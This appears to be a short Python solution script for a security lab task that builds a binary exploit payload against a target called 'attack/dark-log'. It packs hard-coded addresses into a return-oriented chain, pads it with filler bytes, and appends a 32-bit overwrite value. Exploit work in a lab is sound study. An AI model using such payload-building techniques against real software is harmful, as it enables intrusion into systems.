#!/usr/bin/env python3
"""Task 4: build the payload for attack/dark-log.

TODO: replace the empty payload with the bytes required by the lab.
"""
import sys
import struct

p64 = lambda x: struct.pack("<Q", x)
p32 = lambda x: struct.pack("<I", x)

chain  = p64(0x4018a3)   
chain += p64(4)
chain += p64(0x4018a4) 
chain += p64(0x401677)  
chain += p64(0x401834)  

payload  = chain + b"C" * (128 - len(chain))
payload += b"B" * 128
payload += p32(0xa8)     

sys.stdout.buffer.write(payload)